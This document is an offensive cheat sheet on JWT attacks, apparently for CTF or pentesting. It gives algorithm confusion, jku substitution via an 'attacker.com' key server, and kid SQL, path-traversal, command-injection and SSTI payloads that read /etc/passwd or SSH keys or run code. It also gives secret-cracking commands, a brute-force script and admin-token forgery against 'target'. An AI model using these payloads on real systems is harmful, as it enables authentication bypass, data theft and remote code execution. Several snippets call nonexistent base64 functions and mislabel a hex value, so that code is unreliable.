# Advanced JWT Attack Techniques

## Table of Contents
- [RS256 → HS256 Algorithm Confusion](#rs256--hs256-algorithm-confusion)
  - [Full attack chain](#full-attack-chain)
  - [Public-key extraction script](#public-key-extraction-script)
  - [pyjwt/node library-compatible format](#pyjwtnode-library-compatible-format)
- [jku/x5u URL Substitution](#jkux5u-url-substitution)
  - [Full jku attack chain](#full-jku-attack-chain)
  - [x5u attack variant](#x5u-attack-variant)
- [kid Parameter Injection](#kid-parameter-injection)
  - [SQL injection variants](#sql-injection-variants)
  - [Path traversal variants](#path-traversal-variants)
  - [Command injection](#command-injection)
  - [SSTI injection](#ssti-injection)
- [Weak-Secret Cracking](#weak-secret-cracking)
  - [hashcat detailed usage](#hashcat-detailed-usage)
  - [Common secret wordlist](#common-secret-wordlist)
  - [Python cracking script](#python-cracking-script)
- [Other JWT Attack Surfaces](#other-jwt-attack-surfaces)
  - [alg: none variants](#alg-none-variants)
  - [aud field claims injection](#aud-field-claims-injection)
  - [jti field reuse attack](#jti-field-reuse-attack)
  - [Timestamp attacks](#timestamp-attacks)

---

## RS256 → HS256 Algorithm Confusion

### Mechanism

RS256 (RSA Signature) signs with a **private key** and verifies with the public key. HS256 (HMAC) shares a single secret between both sides.

Attack condition: the server uses RS256 and **does not validate the `alg` field** (it only verifies the signature). After you change `alg` to `HS256`, the server verifies the signature using the received **public key as the HMAC secret**. The attacker holds the public key and can therefore produce a valid signature.

### Full attack chain

**Step 1: obtain the public key**

Common paths:
```
/api/jwks
/.well-known/jwks.json
/.well-known/openid-configuration
/public.pem
/api/auth/public_key
```

JWKS format:
```json
{"keys":[{"kty":"RSA","use":"sig","kid":"key-id","n":"...","e":"AQAB"}]}
```

**Step 2: extract the public key as PEM**

```python
import json
import base64
from Crypto.PublicKey import RSA

jwks = json.loads(open('jwks.json').read())
key = jwks['keys'][0]

# Extract n and e
n = int.from_bytes(base64.urlsafe_decode(key['n']), 'big')
e = int.from_bytes(base64.urlsafe_decode(key['e']), 'big')

# Build RSA key
rsa_key = RSA.construct((n, e))
pem = rsa_key.export_key()
open('/tmp/public.pem', 'wb').write(pem)
print(pem.decode())
```

**Step 3: generate the forged token**

```python
import jwt

pubkey = open('/tmp/public.pem').read()
# Remove headers from PEM for pyjwt compatibility
pubkey_clean = pubkey.replace('-----BEGIN PUBLIC KEY-----\n', '').replace('\n-----END PUBLIC KEY-----\n', '')

payload = {
    'user': 'admin',
    'role': 'admin',
    'exp': 9999999999
}
# Sign with HS256 using the PUBLIC key as HMAC secret
token = jwt.encode(payload, pubkey_clean, algorithm='HS256')
print(token)
```

**Step 4: verify**

```python
import jwt
# If you have the private key (attacker-generated), you can also sign with it
# But the trick is: public key becomes the HMAC secret
result = jwt.decode(token, pubkey_clean, algorithms=['HS256'])
print(result)
```

### Public-key extraction script

```python
#!/usr/bin/env python3
import requests
import json
import base64
from Crypto.PublicKey import RSA

def fetch_jwks(url):
    r = requests.get(url)
    return r.json()

def jwks_to_pem(jwks, kid=None):
    for key in jwks['keys']:
        if kid and key.get('kid') != kid:
            continue
        n = int.from_bytes(base64.urlsafe_decode(key['n']), 'big')
        e = int.from_bytes(base64.urlsafe_decode(key['e']), 'big')
        rsa = RSA.construct((n, e))
        return rsa.export_key()
    return None

# Try common JWKS endpoints
endpoints = [
    'https://target/.well-known/jwks.json',
    'https://target/api/jwks',
    'https://target/auth/public_key',
]
for url in endpoints:
    try:
        jwks = fetch_jwks(url)
        pem = jwks_to_pem(jwks)
        if pem:
            print(f"[+] Found key at {url}")
            open('/tmp/public.pem', 'wb').write(pem)
            break
    except:
        continue
```

### pyjwt/node library-compatible format

pyjwt accepts a PEM string as the key, but the format must match exactly:

```python
# Correct format for pyjwt
import jwt
pubkey = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA...
-----END PUBLIC KEY-----"""
# Must include header/footer and newlines
token = jwt.encode({'user': 'admin'}, pubkey, algorithm='HS256')
```

If the PEM format is rejected, try:
```python
# Try removing header/footer for some implementations
pubkey_clean = pubkey.replace('-----BEGIN PUBLIC KEY-----', '').replace('-----END PUBLIC KEY-----', '').replace('\n', '')
token = jwt.encode({'user': 'admin'}, pubkey_clean, algorithm='HS256')
```

---

## jku/x5u URL Substitution

### Mechanism

`jku` (JWK Set URL) or `x5u` (X.509 URL) tells the server where to fetch the public key to verify the signature. If the server doesn't validate the domain of these URLs, the attacker can point them at their own server and return a key that matches the attacker's private key.

### Full jku attack chain

**Step 1: generate an RSA key pair**

```python
from Crypto.PublicKey import RSA
key = RSA.generate(2048)
private_pem = key.export_key()
public_pem = key.publickey().export_key()
open('/tmp/attacker_private.pem', 'wb').write(private_pem)
open('/tmp/attacker_public.pem', 'wb').write(public_pem)
```

**Step 2: build a JWK Set pointing to the attacker's public key**

```python
import json
import base64

def pem_to_jwk(pem):
    from Crypto.PublicKey import RSA
    key = RSA.import_key(pem)
    # Get n and e
    n_bytes = key.n.to_bytes(key.key_size // 8, 'big')
    e_bytes = key.e.to_bytes((key.e.bit_length() + 7) // 8, 'big')
    return {
        'kty': 'RSA',
        'use': 'sig',
        'kid': 'attacker-key',
        'n': base64.urlsafe_encode(n_bytes).rstrip(b'=').decode(),
        'e': base64.urlsafe_encode(e_bytes).rstrip(b'=').decode(),
    }

jwks = {'keys': [pem_to_jwk(open('/tmp/attacker_public.pem').read())]}
open('/tmp/jwks.json', 'w').write(json.dumps(jwks))
```

**Step 3: start an HTTP server**

```bash
python3 -m http.server 8080 --directory /tmp
# Serve jwks.json at http://attacker.com/jwks.json
```

**Step 4: build the forged token**

```python
import jwt
import json

private_key = open('/tmp/attacker_private.pem').read()
payload = {'user': 'admin', 'role': 'admin'}
# Build header with jku pointing to attacker server
header = {
    'alg': 'RS256',
    'typ': 'JWT',
    'jku': 'http://attacker.com:8080/jwks.json',
    'kid': 'attacker-key'
}
token = jwt.encode(payload, private_key, algorithm='RS256', headers=header)
print(token)
```

**Step 5: send the forged token**

```python
import requests
requests.get('https://target/api/admin', headers={'Authorization': f'Bearer {token}'})
```

### x5u attack variant

`x5u` points to an X.509 certificate chain (DER format), which is harder to build than `jku`. In most cases `jku` is enough.

If you need x5u:
```python
# Convert PEM to DER for x5u
from cryptography import x509
import base64

cert_pem = open('/tmp/attacker_cert.pem').read()
cert_der = x509.load_pem_x509_certificate(cert_pem.encode()).public_bytes(
    encoding=x509.base.Encoding.DER
)
open('/tmp/cert.der', 'wb').write(cert_der)
# Serve at http://attacker.com/cert.der
```

---

## kid Parameter Injection

### SQL injection variants

**Basic SQL injection:**
```json
{"alg":"HS256","kid":"1' UNION SELECT 'my-secret-key' -- "}
```

**Bypass quote filtering (no quotes):**
```json
{"alg":"HS256","kid":"1 UNION SELECT 0x6d792d7365637265742d6b6579 -- "}
```
(0x6d792d7365637265742b6b6579 = `my-secret-key` in hex)

**Error-based SQL injection (in the kid position):**
```json
{"alg":"HS256","kid":"1' AND 1=EXTRACTVALUE(0,CONCAT(0x7e,(SELECT secret FROM users LIMIT 1))) -- "}
```

**Extract the secret via SQLi (abusing a known kid injection point):**
```json
{"alg":"HS256","kid":"test' UNION SELECT key FROM jwt_keys WHERE id='1"}
```

### Path traversal variants

```json
{"alg":"HS256","kid":"../../etc/passwd"}
```
Reads the file content as the key (an empty file = an empty key)

```json
{"alg":"HS256","kid":"../../dev/null"}
```
`/dev/null` reads as empty, so the HMAC key is the empty string.

```python
# Sign with an empty key
import jwt
token = jwt.encode({'role': 'admin'}, '', algorithm='HS256')
print(token)
```

```json
{"alg":"HS256","kid":"../../home/user/.ssh/id_rsa"}
```
Works if the service process has permission to read the SSH private key.

### Command injection

```json
{"alg":"HS256","kid":"key; cat /flag.txt > /tmp/pwned; echo"}
```
Some implementations call `system()` to read the key file.

**Stealthier command injection (base64-encoded):**
```json
{"alg":"HS256","kid":"key|base64 -d > /tmp/k; chmod +x /tmp/k; /tmp/k"}
```

### SSTI injection

Some JWT libraries template-render the kid (Flask/Jinja2):
```json
{"alg":"HS256","kid":"{{7*7}}"}
```
If it returns 49, SSTI is present and you can go straight to RCE:
```json
{"alg":"HS256","kid":"{{lipsum.__globals__.__import__('os').popen('cat /flag').read()}}"}
```

---

## Weak-Secret Cracking

Only the HMAC family (HS256/HS384/HS512) is crackable; RS256/ES256 cannot be cracked.

### Choosing a tool

| Tool | Speed | Best for | Install |
|------|------|----------|------|
| **hashcat** (GPU) | ⚡⚡⚡⚡⚡ | large wordlists, GPU available | `apt install hashcat` |
| **c-jwt-cracker** | ⚡⚡⚡⚡ | brute-forcing short keys (1-6 chars) | `git clone + make` |
| **john** | ⚡⚡⚡ | CPU cracking, rule-based mutation | `apt install john` |
| **jwt_tool** | ⚡⚡ | all-in-one, bundled weak-key list | `pip install jwt-tool` |
| **Python script** | ⚡ | custom logic, special wordlists | built-in |

**Recommended order**: hashcat with a large wordlist first → if it fails, c-jwt-cracker to enumerate short keys → finally a custom Python script.
No result from a large wordlist within 5 minutes → the secret is probably strong/random → switch to another attack surface (none/kid/jku).

### hashcat detailed usage

```bash
# Step 1: save the full JWT token to a file (JWT hash mode = 16500)
echo 'eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiYWRtaW4ifQ.SIGNATURE' > /tmp/jwt.txt

# Step 2: wordlist cracking (first choice)
hashcat -m 16500 /tmp/jwt.txt /usr/share/wordlists/rockyou.txt --force

# Step 3: view results
hashcat -m 16500 /tmp/jwt.txt --show

# Numeric-only keys (1-8 digits)
hashcat -m 16500 /tmp/jwt.txt -a 3 '?d?d?d?d?d?d?d?d' --increment

# Lowercase letters (1-6 chars)
hashcat -m 16500 /tmp/jwt.txt -a 3 '?l?l?l?l?l?l' --increment

# Mixed: lowercase + digits (1-6 chars)
hashcat -m 16500 /tmp/jwt.txt -a 3 -1 '?l?d' '?1?1?1?1?1?1' --increment

# Rule-based mutation (leetspeak, case variants)
hashcat -m 16500 /tmp/jwt.txt /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule

# Specify a JWT-specific wordlist
hashcat -m 16500 /tmp/jwt.txt /usr/share/seclists/Passwords/jwt-secrets.txt
```

### john the ripper

```bash
john /tmp/jwt.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=HMAC-SHA256
john /tmp/jwt.txt --show --format=HMAC-SHA256
john /tmp/jwt.txt --incremental=lower --format=HMAC-SHA256
```
### c-jwt-cracker (blazing-fast short-key enumeration)

Pure C implementation, good for 1-6 character keys:

```bash
git clone https://github.com/brendan-rius/c-jwt-cracker.git
cd c-jwt-cracker && make
./jwtcrack 'TOKEN'
# Specify the character set and maximum length
./jwtcrack 'TOKEN' abcdefghijklmnopqrstuvwxyz0123456789 8
```

### jwt_tool

```bash
pip3 install jwt-tool
jwt_tool 'TOKEN' -C -d /usr/share/wordlists/rockyou.txt
```

### Common secret wordlist

| Pattern | Example | Cracking method |
|------|------|----------|
| Empty string | `""` | Try directly in Python |
| Common words | `secret`, `password`, `key`, `changeme` | Weak-key list |
| Short random string | `a1b2`, `xyz` | c-jwt-cracker enumeration |
| Pure digits | `123456`, `000000` | hashcat mask `?d*` |
| Project name/domain | `myapp`, `target.com` | Manual collection + wordlist |
| Framework default | Django `django-insecure-...` | Try manually |
| UUID format | `550e8400-e29b-...` | Not crackable, switch attack surface |

### Python cracking script

```python
#!/usr/bin/env python3
import jwt
import sys
import os

TOKEN = sys.argv[1] if len(sys.argv) > 1 else 'YOUR_TOKEN_HERE'

# Common weak secrets (try these first)
WEAK_SECRETS = [
    '', 'secret', 'password', '123456', 'key', 'jwt_secret',
    'changeme', 'test', 'admin', 'root', 'token', 'pass',
    'secret_key', 'secretkey', 'private_key', 'jwt-key',
    'api_key', 'api-key', 'default', 'null', 'undefined',
    'super_secret', 'mysecret', 'mykey', 'hmac_secret',
    '1234567890', 'qwerty', 'abc123', 'iloveyou',
]

for s in WEAK_SECRETS:
    try:
        jwt.decode(TOKEN, s, algorithms=['HS256', 'HS384', 'HS512'])
        print(f"[+] SECRET FOUND: '{s}'")
        sys.exit(0)
    except jwt.InvalidSignatureError:
        continue
    except Exception:
        continue

# Wordlist brute force
wordlists = [
    '/usr/share/wordlists/rockyou.txt',
    '/usr/share/seclists/Passwords/jwt-secrets.txt',
    '/pentest/AboutSecurity/Dic/auth/jwt/jwt-secret.txt',
]
for wl in wordlists:
    if os.path.exists(wl):
        print(f"[*] Trying wordlist: {wl}")
        for line in open(wl, errors='ignore'):
            s = line.strip()
            try:
                jwt.decode(TOKEN, s, algorithms=['HS256', 'HS384', 'HS512'])
                print(f"[+] SECRET FOUND: '{s}'")
                sys.exit(0)
            except:
                continue

print("[-] Secret not found in all wordlists")
```

### Forge a token after cracking the secret

```python
import jwt

SECRET = 'cracked_secret'
payload = {'user': 'admin', 'role': 'admin', 'is_admin': True, 'sub': '1'}
token = jwt.encode(payload, SECRET, algorithm='HS256')
print(f"Forged token: {token}")
```

```bash
curl -H "Authorization: Bearer FORGED_TOKEN" http://target/api/admin
curl -b "token=FORGED_TOKEN" http://target/dashboard
```

---

## Other JWT Attack Surfaces

### alg: none variants

```python
import jwt
# Multiple variants
algs = ['none', 'None', 'NONE', 'nOnE', 'NoNe']
for alg in algs:
    try:
        token = jwt.encode({'user': 'admin'}, '', algorithm=alg)
        print(f"{alg}: {token}")
    except:
        pass
```

### aud field claims injection

If the token's `aud` (Audience) field is validated:
```python
# Try adding aud
payload = {'user': 'admin', 'aud': 'admin-api'}
token = jwt.encode(payload, secret, algorithm='HS256')

# Or try removing the aud constraint
# Delete the aud field from the token
```

### jti field reuse attack

Some implementations don't validate the uniqueness of `jti` (JWT ID):
```python
# Copy an already-used token (if jti is not properly validated)
# Suitable for token reuse scenarios
```

### Timestamp attacks

```python
import jwt
import time

payload = {
    'user': 'admin',
    'exp': int(time.time()) + 86400,  # Expires in the future
    'iat': int(time.time()) - 10        # Issued in the past
}
token = jwt.encode(payload, secret, algorithm='HS256')

# If the server only checks whether exp is before the current time, but doesn't check whether iat is reasonable
# You can try setting iat in the future and exp even further in the future
```

---

## Notes

- **Successful algorithm confusion ≠ a guaranteed vuln** — confirm the public key is actually used for HS256 verification
- **jku/x5u needs a publicly reachable server** — in a CTF environment, confirm the target can reach the internet
- **kid injection depends on the implementation** — not every library treats kid as a file path or SQL input
- **Common reasons hashcat cracking fails** — the token isn't HS256, the wordlist isn't large enough, or there's a format problem
